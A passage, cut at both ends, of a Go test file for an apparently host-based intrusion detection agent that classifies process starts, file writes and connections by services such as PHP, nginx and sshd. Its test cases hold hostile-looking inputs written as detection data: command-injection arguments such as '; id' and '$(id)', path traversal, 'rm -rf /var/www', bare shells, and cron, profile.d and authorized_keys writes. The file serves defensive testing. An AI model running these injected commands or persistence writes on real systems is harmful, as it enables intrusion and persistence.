		{returned("app.service", 0, "/usr/bin/curl (deleted)", "curl"), StartDownloader},
		{returned("app.service", 0, "/usr/bin/nc.openbsd", "nc"), StartDownloader},
		{returned("app.service", 0, "/usr/bin/python3.14", "python3"), StartScriptRunner},
		{returned("app.service", 0, "/tmp/x", "x"), StartTemporaryFile},
		{returned("app.service", 0, dashExe, "sh"), StartShell},
		{TraceEventPayload{EventName: "exec_exit", RetVal: -2, ExePath: "/usr/bin/curl"}, 0},
		{attempt("app.service", 0, executor, "/bin/sh", "-c id"), StartShell},
		{attempt("app.service", 0, executor, "/bin/sh", ""), StartShell | StartBareShell},
		{attempt("app.service", 0, executor, "/bin/sh", "-s -- a"), StartShell | StartBareShell},
		{attempt("app.service", 0, executor, "/bin/bash", "-l"), StartShell | StartBareShell},
		{attempt("app.service", 0, executor, "/tmp/curl", ""), StartDownloader | StartTemporaryFile},
		{attempt("app.service", 0, executor, "/bin/busybox", "sh"), StartShell | StartBareShell},
		{opened("app.service", 0, dashExe, "/tmp/x", writing), 0},
	} {
		if got := StartKindOf(&tc.ev); got != tc.want {
			t.Errorf("%s %s %q %q: kind %b, want %b", tc.ev.EventName, tc.ev.Filename, tc.ev.ExePath, tc.ev.Args, got, tc.want)
		}
	}
	for _, tc := range []struct {
		ev   TraceEventPayload
		want ServiceKind
	}{
		{returned(phpUnit, 0, phpExe, "php-fpm8.5"), ServiceScriptHost},
		{returned("redis-server.service", 999, "/usr/bin/redis-check-rdb", "redis-server"), ServiceServer},
		{returned("lsws.service", 0, "/usr/local/lsws/lsphp83/bin/lsphp83", "lsphp"), ServiceScriptHost},
		{returned("apache2.service", 0, "/usr/sbin/apache2", "apache2"), ServiceScriptHost},
		{returned("httpd.service", 0, "/usr/sbin/httpd", "httpd"), ServiceScriptHost},
		{returned(pgUnit, 106, pgExe, "postgres"), ServiceScriptHost},
		{returned("postfix.service", 0, "/usr/libexec/postfix/master", "master"), ServiceScriptHost},
		{returned("exim4.service", 101, "/usr/sbin/exim4", "exim4"), ServiceScriptHost},
		{returned(cronUnit, 0, "/usr/sbin/exim4", "sendmail"), 0},
		{childOf("php-fpm8.5", attempt(phpUnit, 33, dashExe, "/usr/bin/id", "")), ServiceScriptHost},
		{TraceEventPayload{Comm: "nginx"}, ServiceServer},
		{named("nginx", attempt("nginx.service", 0, dashExe, "/usr/bin/id", "")), 0},
	} {
		if got := ServiceKindOf(&tc.ev); got != tc.want {
			t.Errorf("%q %q: service kind %b, want %b", tc.ev.ExePath, tc.ev.Comm, got, tc.want)
		}
	}
}

func TestScriptArgument(t *testing.T) {
	for _, tc := range []struct{ program, args, want string }{
		{"/usr/bin/python3", "-W ignore /tmp/x.py a", "/tmp/x.py"},
		{"/usr/bin/python3", "-Wignore::DeprecationWarning x.py", "x.py"},
		{"/usr/bin/python3", "-c print()", ""},
		{"/usr/bin/python3", "-m venv /tmp/v", ""},
		{"/usr/bin/python3", "- /tmp/data", ""},
		{"perl", "-Mstrict -ne print /tmp/in", ""},
		{"perl", "-MData::Dumper -I lib x.pl", "x.pl"},
		{"bash", "-eo pipefail run.sh", "run.sh"},
		{"sh", "-- x", "x"},
		{"sh", "-ec id", ""},
		{"php", "-d a=1 -f /tmp/x.php", "/tmp/x.php"},
		{"php8.5", "-f/tmp/x.php", "/tmp/x.php"},
		{"php", "-r echo 1;", ""},
		{"/lib64/ld-linux-x86-64.so.2", "--library-path /l /tmp/x", "/tmp/x"},
		{"ls", "/tmp/x", ""},
		{"/usr/bin/nodejs", "--require ./a -r b --max-old-space-size=4096 /tmp/x.js", "/tmp/x.js"},
		{"node", "-e process.exit()", ""},
		{"node", "--eval 1", ""},
		{"", "/tmp/x", ""},
	} {
		if got := ScriptArgument(tc.program, tc.args); got != tc.want {
			t.Errorf("%s %s: %q, want %q", tc.program, tc.args, got, tc.want)
		}
	}
}

func TestListEntry(t *testing.T) {
	start := func(target string) ListKey { return ListKey{phpUnit, QuestionStart, target} }
	write := func(target string) ListKey { return ListKey{phpUnit, QuestionWrite, target} }
	connect := func(target string) ListKey { return ListKey{phpUnit, QuestionConnect, target} }
	run := func(file, name string) TraceEventPayload { return returned(phpUnit, 33, file, name) }
	for _, tc := range []struct {
		ev   TraceEventPayload
		want ListKey
	}{
		{fromPHPShell("/usr/bin/python3", "-c 1"), start("python")},
		{run("/usr/bin/python3.14", "python3"), start("python")},
		{fromPHPShell("/usr/local/bin/curl", ""), start("curl")},
		{run("/usr/bin/curl", "curl"), start("curl")},
		{run("/usr/bin/curl", "u"), start("curl")},
		{run("/usr/bin/nc.openbsd", "nc"), start("nc")},
		{run("/tmp/go-build123/x", "x"), start("temporary file")},
		{fromPHPShell("/usr/bin/sh", "/tmp/a1b2.sh"), start("temporary file")},
		{run("/memfd:a (deleted)", "3"), start("file in memory")},
		{phpShell("id"), start("sh")},
		{run(dashExe, "sh"), start("sh")},
		{run("/usr/bin/bash", "sh"), start("sh")},
		{run("/usr/bin/bash", "bash"), start("bash")},
		{run(dashExe, "deploy-20261226"), start("sh deploy-*")},
		{run("/usr/bin/python3.14", "manage.py"), start("python manage.py")},
		{run("/usr/bin/php8.5", "composer"), start("php composer")},
		{run("/usr/bin/id", "id"), start("/usr/bin/id")},
		{run("/var/www/releases/20261226120000/bin/tool", "tool"), start("/var/www/releases/*/bin/tool")},
		{run("/srv/app/3f9a2c1/tool", "tool"), start("/srv/app/*/tool")},
		{run("/usr/lib/postgresql/18/bin/pg_dump", "pg_dump"), start("/usr/lib/postgresql/*/bin/pg_dump")},
		{opened(phpUnit, 33, phpExe, "/etc/cron.d/job", writing), write("/etc/cron.d/job")},
		{opened(phpUnit, 33, phpExe, "/var/spool/cron/crontabs/tmp.Xa1b2c", writing), write("/var/spool/cron/crontabs/tmp.*")},
		{renamed(phpUnit, 33, phpExe, "/tmp/x", "/etc/profile.d/x.sh"), write("/etc/profile.d/x.sh")},
		{opened(phpUnit, 33, phpExe, "/etc/hosts", writing), write("/etc/hosts")},
		{opened(phpUnit, 33, phpExe, "/etc/hosts", 0), ListKey{}},
		{opened(phpUnit, 33, phpExe, "/var/www/html/a", writing), ListKey{}},
		{connected(phpUnit, 33, phpExe, "203.0.113.5", 443), connect(":443")},
		{connected(phpUnit, 33, phpExe, "10.0.0.5", 3306), connect("10.0.0.5:3306")},
		{connected(phpUnit, 33, phpExe, "127.0.0.1", 6379), connect("127.0.0.1:6379")},
		{connected(phpUnit, 33, phpExe, "fd00::1", 443), connect("[fd00::1]:443")},
		{connected(phpUnit, 33, dashExe, "203.0.113.5", 443), connect("sh :443")},
		{connected(phpUnit, 33, phpExe, "10.0.0.5", 0), ListKey{}},
		{TraceEventPayload{EventName: "connect", Unit: phpUnit, AddrFamily: 1, Port: 1}, ListKey{}},
		{TraceEventPayload{EventName: "exec_exit", RetVal: -2, Unit: phpUnit, ExePath: phpExe}, ListKey{}},
		{returned("session-2.scope", 0, "/usr/bin/curl", "curl"), ListKey{}},
	} {
		got, ok := ListEntry(&tc.ev)
		if got != tc.want || ok != (tc.want != ListKey{}) {
			t.Errorf("%s %s %s %q: %+v %v, want %+v", tc.ev.EventName, tc.ev.Filename, tc.ev.ExePath, tc.ev.Comm, got, ok, tc.want)
		}
	}
}

func TestListKeysAreBoundedAndStayApart(t *testing.T) {
	long := "/srv/" + strings.Repeat("é", 2000)
	a := returned(strings.Repeat("u", 4000)+".service", 33, long+"a", "x")
	b := a
	b.ExePath = long + "b"
	image := inImage(strings.Repeat("é", 1000), a)
	control := returned("a\nb\x00.service", 33, "/srv/x\x1b[31m\u202E\ny\xff", "x")
	keys := map[ListKey]bool{}
	for _, ev := range []TraceEventPayload{a, b, image, control} {
		key, ok := ListEntry(&ev)
		text := key.Service + key.Target
		if !ok || len(key.Service) > maxServiceBytes || len(key.Target) > maxTargetBytes || !utf8.ValidString(text) ||
			strings.ContainsFunc(text, func(r rune) bool { return unicode.IsControl(r) || unicode.Is(unicode.Cf, r) }) {
			t.Errorf("key %q %v", key, ok)
		}
		keys[key] = true
	}
	if len(keys) != 4 {
		t.Errorf("%d keys for 4 different events", len(keys))
	}
}

func TestEntryStates(t *testing.T) {
	watched := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	early, late := watched.Add(LearningPeriod-time.Second), watched.Add(LearningPeriod)
	id := returned(phpUnit, 33, "/usr/bin/id", "id")
	curl := returned(phpUnit, 33, "/usr/bin/curl", "curl")
	cronFile := opened(phpUnit, 33, phpExe, "/etc/cron.d/x", writing)
	for _, tc := range []struct {
		name     string
		current  EntryState
		ev       TraceEventPayload
		known    ServiceKind
		reported bool
		at       time.Time
		want     EntryState
	}{
		{"harmless while learning", "", id, 0, false, early, EntryLearned},
		{"curl while learning, no check", "", curl, 0, false, early, EntryPleaseCheck},
		{"curl while learning, reported", "", curl, 0, true, early, EntryLearned},
		{"a cron file while learning", "", cronFile, 0, false, early, EntryPleaseCheck},
		{"first seen after learning", "", id, 0, false, late, EntryNew},
		{"reported after learning", "", curl, 0, true, late, EntryNew},
		{"a connection", "", connected(phpUnit, 33, phpExe, "203.0.113.5", 443), 0, false, late, EntryLearned},
		{"learned stays", EntryLearned, id, 0, false, late, EntryLearned},
		{"please check stays", EntryPleaseCheck, curl, 0, false, late, EntryPleaseCheck},
		{"new stays until accepted", EntryNew, id, 0, false, early, EntryNew},
		{"accepted stays", EntryAccepted, curl, 0, false, late, EntryAccepted},
		{"the shell of PHP", "", returned(phpUnit, 33, dashExe, "sh"), ServiceScriptHost, false, late, EntryLearned},
		{"sendmail for PHP", "", returned(phpUnit, 33, "/usr/sbin/sendmail", "sendmail"), ServiceScriptHost, false, late, EntryLearned},
		{"sendmail for cron, a link to exim", "", returned(cronUnit, 0, "/usr/sbin/exim4", "sendmail"), 0, false, late, EntryLearned},
		{"the password check for sshd", "", returned(sshUnit, 0, "/usr/sbin/unix_chkpwd", "unix_chkpwd"), 0, false, late, EntryLearned},
		{"the password check for cron", "", returned(cronUnit, 0, "/usr/sbin/unix_chkpwd", "unix_chkpwd"), 0, false, late, EntryLearned},
		{"mail for anacron", "", returned("anacron.service", 0, "/usr/sbin/sendmail", "sendmail"), 0, false, late, EntryLearned},
		{"the password check for cronie", "", returned("cronie.service", 0, "/usr/sbin/unix_chkpwd", "unix_chkpwd"), 0, false, late, EntryLearned},
		{"a shell in another service", "", returned("app.service", 33, dashExe, "sh"), 0, false, late, EntryNew},
		{"an event with no entry", "", opened(phpUnit, 33, phpExe, "/var/www/a", 0), 0, false, late, ""},
	} {
		got := EntryStateAt(tc.current, &tc.ev, tc.known, tc.reported, watched, tc.at)
		if got != tc.want || got.Alarms() != (tc.want == EntryNew) {
			t.Errorf("%s: %q, want %q", tc.name, got, tc.want)
		}
	}
}

func behaviourRule(check string) DetectionRule {
	high := 3
	return DetectionRule{ID: "b-" + check, Name: check, Enabled: true, Action: RuleActionEscalate, SeverityOverride: &high,
		Conditions: []RuleCondition{{Field: BehaviourField, Op: "eq", Value: check}}}
}

func TestBehaviourRule(t *testing.T) {
	ev := attempt(phpUnit, 33, phpExe, "/usr/bin/curl", "")
	for _, check := range BehaviourChecks {
		r := behaviourRule(check)
		if err := r.Validate(); err != nil {
			t.Fatalf("%s: %v", check, err)
		}
		if name, ok := r.BehaviourCheck(); !ok || name != check {
			t.Fatalf("%s: read back as %q %v", check, name, ok)
		}
		e := ev
		if _, id := NewTraceRuleEvaluator([]DetectionRule{r}).Apply(&e); id != "" {
			t.Errorf("%s: the rule evaluator matched an event", check)
		}
	}
	for name, change := range map[string]func(*DetectionRule){
		"neq":           func(r *DetectionRule) { r.Conditions[0].Op = "neq" },
		"unknown check": func(r *DetectionRule) { r.Conditions[0].Value = "other" },
		"not text":      func(r *DetectionRule) { r.Conditions[0].Value = 1.0 },
		"suppress":      func(r *DetectionRule) { r.Action = RuleActionSuppress },
		"a second condition": func(r *DetectionRule) {
			r.Conditions = append(r.Conditions, RuleCondition{Field: "comm", Op: "eq", Value: "x"})
		},
	} {
		r := behaviourRule(CheckServerStart)
		change(&r)
		if r.Validate() == nil {
			t.Errorf("%s: accepted", name)
		}
	}
}

// An agent without unit and first_seen sends events that are decided as before, which is why the
// fields need no new TraceForwardRevision (TestTraceForwardRevisionGolden pins those decisions).
// first_seen lets through what would only not be stored.
func TestForwardFilterFirstSeenAndUnit(t *testing.T) {
	var rules []DetectionRule
	for _, check := range BehaviourChecks {
		rules = append(rules, behaviourRule(check))
	}
	f, msg := mustForwardFilter(t, forwardTestRules(), forwardTestChains())
	if _, with := mustForwardFilter(t, append(rules, forwardTestRules()...), forwardTestChains()); string(with) != string(msg) {
		t.Fatal("a behaviour rule reached the filter of the agent")
	}
	decide := func(ev TraceEventPayload) (TraceForwardVerdict, string) {
		raw, err := json.Marshal(ev)
		if err != nil {
			t.Fatal(err)
		}
		return f.Decide(raw)
	}
	let := 0
	for _, ev := range traceForwardGoldenCorpus() {
		want, rule := decide(ev)
		placed := ev
		placed.Unit, placed.Cwd = "app.service", "/tmp"
		if got, id := decide(placed); got != want || id != rule {
			t.Fatalf("%+v with unit and cwd: %v %q, want %v %q", ev, got, id, want, rule)
		}
		marked := placed
		marked.FirstSeen = true
		if want == TraceForwardUnstored {
			want, rule = TraceForwardSend, ""
			let++
		}
		if got, id := decide(marked); got != want || id != rule {
			t.Fatalf("%+v marked: %v %q, want %v %q", ev, got, id, want, rule)
		}
	}
	if let == 0 {
		t.Fatal("the corpus has no event that the mark let through")
	}
}

const containerID = "0f3a9c1d2e4b5a69788796a5b4c3d2e1f00f1e2d3c4b5a69788796a5b4c3d2e1"

// unread is an event whose program file the agent could not read.
func unread(ev TraceEventPayload) TraceEventPayload { ev.ExePath = ""; return ev }

// asked is a return of an exec that named file.
func asked(file string, ev TraceEventPayload) TraceEventPayload { ev.AskedPath = file; return ev }

// fresh is an event of a cgroup the agent has just first seen.
func fresh(ev TraceEventPayload) TraceEventPayload { ev.UnitFresh = true; return ev }

func onHost(ev TraceEventPayload) TraceEventPayload { ev.ExeOnHost = true; return ev }

func action(a int, ev TraceEventPayload) TraceEventPayload { ev.Action = a; return ev }

func TestPolicyActionsAndOutcomes(t *testing.T) {
	ev := attempt(phpUnit, 33, phpExe, "/usr/bin/curl", "")
	update := ev
	update.OutcomeUpdate = true
	for _, tc := range []struct {
		name   string
		ev     TraceEventPayload
		judged bool
	}{
		{"alert", action(1, ev), true},
		{"simulated kill", action(3, ev), true},
		{"kill", action(2, ev), false},
		{"block", action(4, ev), false},
		{"outcome update", update, false},
	} {
		_, listed := ListEntry(&tc.ev)
		if got := CheckBehaviour(CheckScriptHost, &tc.ev, 0); got != tc.judged || listed != tc.judged {
			t.Errorf("%s: check %v, listed %v, want %v", tc.name, got, listed, tc.judged)
		}
	}
}

// The kind an event shows counts for it, whatever is known of its service.
func TestAnEventShowsItsOwnKind(t *testing.T) {
	ev := attempt(phpUnit, 33, phpExe, "/usr/bin/curl", "")
	if !CheckBehaviour(CheckScriptHost, &ev, 0) {
		t.Error("the start by PHP is not reported without a known kind")
	}
	sh := childOf("php-fpm8.5", returned(phpUnit, 33, dashExe, "sh"))
	if got := EntryStateAt("", &sh, 0, false, time.Time{}, time.Time{}.Add(8*24*time.Hour)); got != EntryLearned {
		t.Errorf("the shell of PHP: %q, want the ready entry", got)
	}
}

func TestStartsAServerMakesItself(t *testing.T) {
	server := []string{CheckServerStart}
	varnish := func(args string) events {
		return events{attempt("varnish.service", 999, "/usr/sbin/varnishd", "/bin/sh", args)}
	}
	light := func(uid int, file, args string) events {
		return events{attempt("lighttpd.service", uid, "/usr/sbin/lighttpd", file, args)}
	}
	var cases []behaviourCase
	for _, args := range []string{
		"-c exec gcc -g -O2 -fpic -shared -o a.so a.c",
		"-c exec x86_64-linux-gnu-gcc-13 -o a.so a.c",
		"-c -- exec clang-17.0 -o a.so a.c",
		"-c exec cc -o a.so a.c",
		"-c rm -rf vmod_cache vext_cache worker_tmpdir",
		"-c rm -rf -- _.vsm_mgt",
		"-c -- rm -rf _.vsm_child",
	} {
		cases = append(cases, behaviourCase{"varnishd " + args, varnish(args), nil})
	}
	for _, args := range []string{
		"-c exec gcc a.c; id", "-c exec gcc a.c | id", "-c exec gcc a.c & id", "-c exec gcc $(id)", "-c exec gcc `id`",
		"-c exec gcc a.c\nid", "-c exec /var/www/gcc a.c", "-c exec gccx a.c", "-c gcc a.c", "-c exec id",
		"-c rm -rf vmod_cache", "-c rm -rf _.vsm_mgt /var/www", "-c rm -rf /var/www", "exec",
	} {
		cases = append(cases, behaviourCase{"varnishd " + args, varnish(args), server})
	}
	cases = append(cases,
		behaviourCase{"varnishd removes its folder itself", events{attempt("varnish.service", 0, "/usr/sbin/varnishd", "/bin/rm", "-rf -- _.vsm_child")}, nil},
		behaviourCase{"varnishd removes another folder", events{attempt("varnish.service", 0, "/usr/sbin/varnishd", "/bin/rm", "-rf /var/www")}, server},
		behaviourCase{"nginx runs a compiler", events{attempt("nginx.service", 33, "/usr/sbin/nginx", "/bin/sh", "-c exec gcc a.c")}, server},

		behaviourCase{"lighttpd reads its mime types", light(0, "/usr/share/lighttpd/create-mime.conf.pl", ""), nil},
		behaviourCase{"lighttpd asks for IPv6", light(0, "/bin/sh", "-c /usr/share/lighttpd/use-ipv6.pl 80"), nil},
		behaviourCase{"lighttpd starts PHP", light(33, "/usr/bin/php-cgi", ""), nil},
		behaviourCase{"lighttpd starts PHP by a shell", light(33, "/bin/sh", "-c exec /usr/bin/php-cgi8.3"), nil},
		behaviourCase{"its scripts after it left root", light(33, "/usr/share/lighttpd/use-ipv6.pl", ""), server},
		behaviourCase{"a php-cgi of a website", light(33, "/var/www/php-cgi", ""), server},
		behaviourCase{"a path that leaves the folder", light(0, "/bin/sh", "-c /usr/share/lighttpd/../../../var/www/x"), server},
		behaviourCase{"a second command", light(0, "/bin/sh", "-c /usr/share/lighttpd/use-ipv6.pl; id"), server},
		behaviourCase{"a shell without a command", light(0, "/bin/sh", "-c "), server},
	)
	checkHits(t, cases)
}

func TestLoginAndServerStartsByPlace(t *testing.T) {
	login := []string{CheckLoginService}
	server := []string{CheckServerStart}
	sshd := func(uid int, file string) events { return events{attempt(sshUnit, uid, "/usr/sbin/sshd", file, "")} }
	nginx := func(file string) events { return events{attempt("nginx.service", 0, "/usr/sbin/nginx", file, "")} }
	checkHits(t, []behaviourCase{
		{"the password check by name only", sshd(0, "/var/www/unix_chkpwd"), login},
		{"the certificate handler of Entra ID", sshd(0, "/usr/sbin/aad_certhandler"), nil},
		{"sshd not as root", sshd(105, "/usr/bin/id"), nil},
		{"a server runs itself by its link", nginx("/proc/self/exe"), nil},
		{"a new nginx in /usr/local/sbin", nginx("/usr/local/sbin/nginx"), nil},
		{"a program called nginx in /opt", nginx("/opt/x/nginx"), server},
		{"a program called nginx in another folder of /usr/local", nginx("/usr/local/share/x/nginx"), server},
	})
}

func TestTimersAndContainersShareNoKind(t *testing.T) {
	for _, unit := range []string{"cron.service", "crond.service", "cronie.service", "anacron.service", "atd.service"} {
		job := returned(unit, 33, "/usr/bin/php-cgi8.3", "php-cgi")
		if kind := ServiceKindOf(&job); kind != 0 {
			t.Errorf("%s: kind %b", unit, kind)
		}
		curl := attempt(unit, 33, dashExe, "/usr/bin/curl", "")
		if CheckBehaviour(CheckScriptHost, &curl, ServiceScriptHost) {
			t.Errorf("%s: a job is judged by what another job ran", unit)
		}
	}
	curl := attempt("docker-"+containerID+".scope", 33, dashExe, "/usr/bin/curl", "")
	if CheckBehaviour(CheckScriptHost, &curl, ServiceScriptHost) {
		t.Error("a container without image takes the kind known of its shared name")
	}
	if image := inImage("php:8.5", curl); !CheckBehaviour(CheckScriptHost, &image, ServiceScriptHost) {
		t.Error("the kind of an image is not used")
	}
	if own := childOf("php-fpm", curl); !CheckBehaviour(CheckScriptHost, &own, 0) {
		t.Error("what the event itself shows is not used")
	}
}

func TestBareShells(t *testing.T) {
	for _, args := range []string{"/dev/stdin", "/dev/fd/63", "/proc/self/fd/0", "-s", "-i /dev/stdin", ""} {
		ev := attempt("app.service", 33, executor, "/bin/bash", args)
		if key, _ := ListEntry(&ev); StartKindOf(&ev)&StartBareShell == 0 || key.Target != "bare bash" {
			t.Errorf("bash %q: target %q", args, key.Target)
		}
	}
	for _, args := range []string{"deploy.sh", "-c id"} {
		ev := attempt("app.service", 33, executor, "/bin/bash", args)
		if key, _ := ListEntry(&ev); key.Target != "bash" {
			t.Errorf("bash %q: target %q", args, key.Target)
		}
	}
	first := func(ev TraceEventPayload) TraceEventPayload { return named(runcInit, ev) }
	bare := func(image string) TraceEventPayload {
		return inImage(image, first(attempt("docker-"+containerID+".scope", 0, "/usr/bin/runc", "/bin/sh", "")))
	}
	checkHits(t, []behaviourCase{
		{"a shell as the first process of a container", events{bare("alpine:3")}, nil},
		{"the same in a container of a server", events{
			inImage("nginx:1.29", returned("docker-"+containerID+".scope", 0, "/usr/sbin/nginx", "nginx")),
			bare("nginx:1.29"),
		}, []string{CheckTemporaryStart}},
		{"a process that calls itself runc in a service of the host", events{
			first(attempt("app.service", 33, "/usr/bin/node", "/bin/sh", "")),
		}, []string{CheckTemporaryStart}},
		{"a file in /tmp as the first process", events{first(attempt("docker-"+containerID+".scope", 0, "/usr/bin/runc", "/tmp/x", ""))}, []string{CheckTemporaryStart}},
	})
}

func TestNamesOfPrograms(t *testing.T) {
	for name, want := range map[string]string{
		"ld-2.31.so": "ld-linux", "ld.so": "ld-linux", "ld.so.1": "ld-linux", "ld64.so.2": "ld-linux",
		"ld-linux-x86-64.so.2": "ld-linux", "ld-musl-x86_64.so.1": "ld-linux", "ld": "ld",
		"perl5.40-x86_64-linux-gnu": "perl", "busybox.static": "busybox", "bash-static": "bash",
	} {
		if got := programName(name); got != want {
			t.Errorf("%s: %q, want %q", name, got, want)
		}
	}
	php := returned("frankenphp.service", 33, "/usr/bin/frankenphp", "frankenphp")
	if ServiceKindOf(&php) != ServiceScriptHost {
		t.Error("frankenphp runs PHP")
	}
}

// What exec_exit is listed under when the path asked for is not the file that runs.
func TestListEntryOfTheAskedPath(t *testing.T) {
	run := func(file, name, path string) TraceEventPayload {
		return asked(path, returned("app.service", 33, file, name))
	}
	const busybox = "/bin/busybox"
	for _, tc := range []struct {
		ev   TraceEventPayload
		want string
	}{
		{run("/usr/bin/bash", "run-x7Gq.sh", "/tmp/build/run-x7Gq.sh"), "temporary file"},
		{run(dashExe, "pam-notify.sh", "/usr/local/sbin/pam-notify.sh"), "/usr/local/sbin/pam-notify.sh"},
		{attempt("app.service", 0, sshdSess, "/usr/local/sbin/pam-notify.sh", ""), "/usr/local/sbin/pam-notify.sh"},
		{run(dashExe, "backup.sh", "/usr/local/bin/backup.sh"), "/usr/local/bin/backup.sh"},
		{run(dashExe, "backup.sh", "/home/a/backup.sh"), "/home/a/backup.sh"},
		{run("/usr/bin/python3.14", "pip3", "/usr/bin/pip3"), "/usr/bin/pip*"},
		{run("/usr/bin/env", "job.py", "/srv/job.py"), "/srv/job.py"},
		{inDir("/srv", run(dashExe, "job.sh", "job.sh")), "/srv/job.sh"},
		{run(dashExe, "sh", "/bin/sh"), "sh"},
		{run("/usr/bin/python3.14", "python3", "/usr/bin/python3"), "python"},
		{run("/usr/bin/python3.14", "exe", "/proc/self/exe"), "python"},
		{run("/usr/bin/mawk", "awk", "/usr/bin/awk"), "/usr/bin/mawk"},
		{unread(run("", "id", "/usr/bin/id")), "/usr/bin/id"},
		{unread(run("", "curl", "/usr/bin/curl")), "curl"},
		{unread(run("", "backup.sh", "/home/a/backup.sh")), "/home/a/backup.sh"},
		{unread(run("", "id", "")), "id"},
		{run(busybox, "ls", "/bin/ls"), "busybox ls"},
		{run(busybox, "base64", "/usr/bin/base64"), "busybox base64"},
		{run("/bin/busybox.static", "ls", "/bin/ls"), "busybox ls"},
		{run(busybox, "wget", "/usr/bin/wget"), "wget"},
		{run(busybox, "sh", "/bin/sh"), "sh"},
		{run(busybox, "backup.sh", "/usr/local/bin/backup.sh"), "/usr/local/bin/backup.sh"},
		{run(busybox, "busybox", busybox), busybox},
		{attempt("app.service", 33, executor, busybox, "ls -l"), "busybox ls"},
	} {
		key, _ := ListEntry(&tc.ev)
		if key.Target != tc.want {
			t.Errorf("%s %q asked %q: %q, want %q", tc.ev.ExePath, tc.ev.Comm, tc.ev.AskedPath, key.Target, tc.want)
		}
	}
	for _, tc := range []struct {
		ev   TraceEventPayload
		want StartKind
	}{
		{unread(returned("app.service", 33, "", "curl")), StartDownloader},
		{unread(run("", "x", "/tmp/x")), StartTemporaryFile},
		{run("/usr/bin/bash", "run.sh", "/dev/shm/run.sh"), StartShell | StartTemporaryFile},
		{run("/usr/bin/curl", "u", "/tmp/u"), StartDownloader | StartTemporaryFile},
	} {
		if got := StartKindOf(&tc.ev); got != tc.want {
			t.Errorf("%q asked %q: kind %b, want %b", tc.ev.ExePath, tc.ev.AskedPath, got, tc.want)
		}
	}
}

func TestListTargetsFoldWhatDiffers(t *testing.T) {
	write := func(file string) TraceEventPayload { return opened("app.service", 0, dashExe, file, writing) }
	for _, tc := range []struct{ file, want string }{
		{"/etc/letsencrypt/live/shop.example.org/privkey.pem", "/etc/letsencrypt/live/*/privkey.pem"},
		{"/etc/cron.d/0b7e6c1a-93f4-4ad2-9c3e-5b1a7d2e8f90", "/etc/cron.d/*"},
		{"/etc/cron.d/sedA1b2Cd", "/etc/cron.d/sed*"},
		{"/etc/cron.d/sedation", "/etc/cron.d/sedation"},
		{"/etc/cron.d/live/shop.example.org/job", "/etc/cron.d/live/shop.example.org/job"},
	} {
		ev := write(tc.file)
		if key, _ := ListEntry(&ev); key.Target != tc.want {
			t.Errorf("%s: %q, want %q", tc.file, key.Target, tc.want)
		}
	}
	relative := renamed("app.service", 0, dashExe, "/tmp/k", "srv/.ssh/authorized_keys")
	if key, ok := ListEntry(&relative); ok {
		t.Errorf("a relative target of a rename is listed: %q", key.Target)
	}
}

func TestEntryStatesByTimeAndPlace(t *testing.T) {
	const day = 24 * time.Hour
	watched := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	state := func(ev TraceEventPayload, after time.Duration) EntryState {
		return EntryStateAt("", &ev, ServiceScriptHost, false, watched, watched.Add(after))
	}
	id := returned("app.service", 33, "/usr/bin/id", "id")
	if state(id, 6*day) != EntryLearned || state(id, 7*day) != EntryNew {
		t.Errorf("a service is watched for seven days: %q on the sixth, %q after", state(id, 6*day), state(id, 7*day))
	}
	script := func(path string) TraceEventPayload {
		return asked(path, returned(phpUnit, 33, dashExe, "sendmail"))
	}
	for name, ev := range map[string]TraceEventPayload{
		"a program called sendmail in a website": returned(phpUnit, 33, "/var/www/sendmail", "sendmail"),
		"a script called sendmail in a website":  script("/var/www/sendmail"),
		"a shell in a website":                   returned(phpUnit, 33, "/var/www/sh", "sh"),
		"a write of a file called sendmail":      opened(phpUnit, 33, phpExe, "/usr/lib/systemd/system/sendmail", writing),
		"the password check by name only":        returned(sshUnit, 0, "/var/www/unix_chkpwd", "unix_chkpwd"),
		"a PHP of a website":                     returned(phpUnit, 33, "/var/www/php-fpm8.3", "php-fpm8.3"),
		"a session program of a website":         returned(sshUnit, 0, "/var/www/sshd-session", "sshd-session"),
		"a PHP that others can change":           returned(phpUnit, 0, "/usr/local/sbin/php-fpm", "php-fpm"),
		"an sshd that others can change":         returned(sshUnit, 0, "/usr/local/bin/sshd", "sshd"),
		"PHP that a page starts":                 returned(phpUnit, 33, phpExe, "php-fpm8.3"),
		"sshd that is not run by root":           returned(sshUnit, 33, "/usr/sbin/sshd", "sshd"),
		"sshd in the service of PHP":             returned(phpUnit, 0, "/usr/sbin/sshd", "sshd"),
		"sendmail that is a program of a website": asked("/usr/sbin/sendmail",
			returned(phpUnit, 33, "/var/www/mail", "sendmail")),
	} {
		if got := state(ev, 8*day); got != EntryNew {
			t.Errorf("%s: %q, want new", name, got)
		}
	}
	link := func(file string) TraceEventPayload {
		return asked("/usr/sbin/sendmail", returned(phpUnit, 33, file, "sendmail"))
	}
	for name, ev := range map[string]TraceEventPayload{
		"sendmail that is msmtp":                 link("/usr/bin/msmtp"),
		"sendmail that is busybox":               link("/bin/busybox"),
		"a script of the system called sendmail": script("/usr/sbin/sendmail"),
		"PHP built by root":                      onHost(returned(phpUnit, 0, "/usr/local/sbin/php-fpm", "php-fpm")),
		"PHP of an official image":               inImage("php:8.4-fpm", returned("docker-4f2a9c.scope", 0, "/usr/local/sbin/php-fpm", "php-fpm")),
		"PHP that runs its own file again":       returned(phpUnit, 0, phpExe, "php-fpm8.3"),
		"the session program of an updated sshd": returned(sshUnit, 0, "/usr/libexec/openssh/sshd-session", "sshd-session"),
		"the password check of one connection":   returned("sshd@3-192.0.2.1:22-198.51.100.7:5.service", 0, "/usr/sbin/unix_chkpwd", "unix_chkpwd"),
	} {
		if got := state(ev, 8*day); got != EntryLearned {
			t.Errorf("%s: %q, want the ready entry", name, got)
		}
	}
}

// A service that was running when the agent came starts many programs for the first time at its next
// restart.
func TestStartsOfAServiceThatIsComingUp(t *testing.T) {
	watched := time.Date(2026, 1, 1, 0, 0, 0, 0, time.UTC)
	late := watched.Add(8 * 24 * time.Hour)
	run := func(file, name, path string) TraceEventPayload {
		return asked(path, returned("app.service", 33, file, name))
	}
	python := func() TraceEventPayload { return run("/usr/bin/python3.14", "python3", "/usr/bin/python3") }
	for _, tc := range []struct {
		name string
		ev   TraceEventPayload
		want EntryState
	}{
		{"a program", fresh(returned("app.service", 33, "/usr/bin/id", "id")), EntryLearned},
		{"the same later", returned("app.service", 33, "/usr/bin/id", "id"), EntryNew},
		{"a shell with a script", fresh(run(dashExe, "start.sh", "/opt/app/start.sh")), EntryLearned},
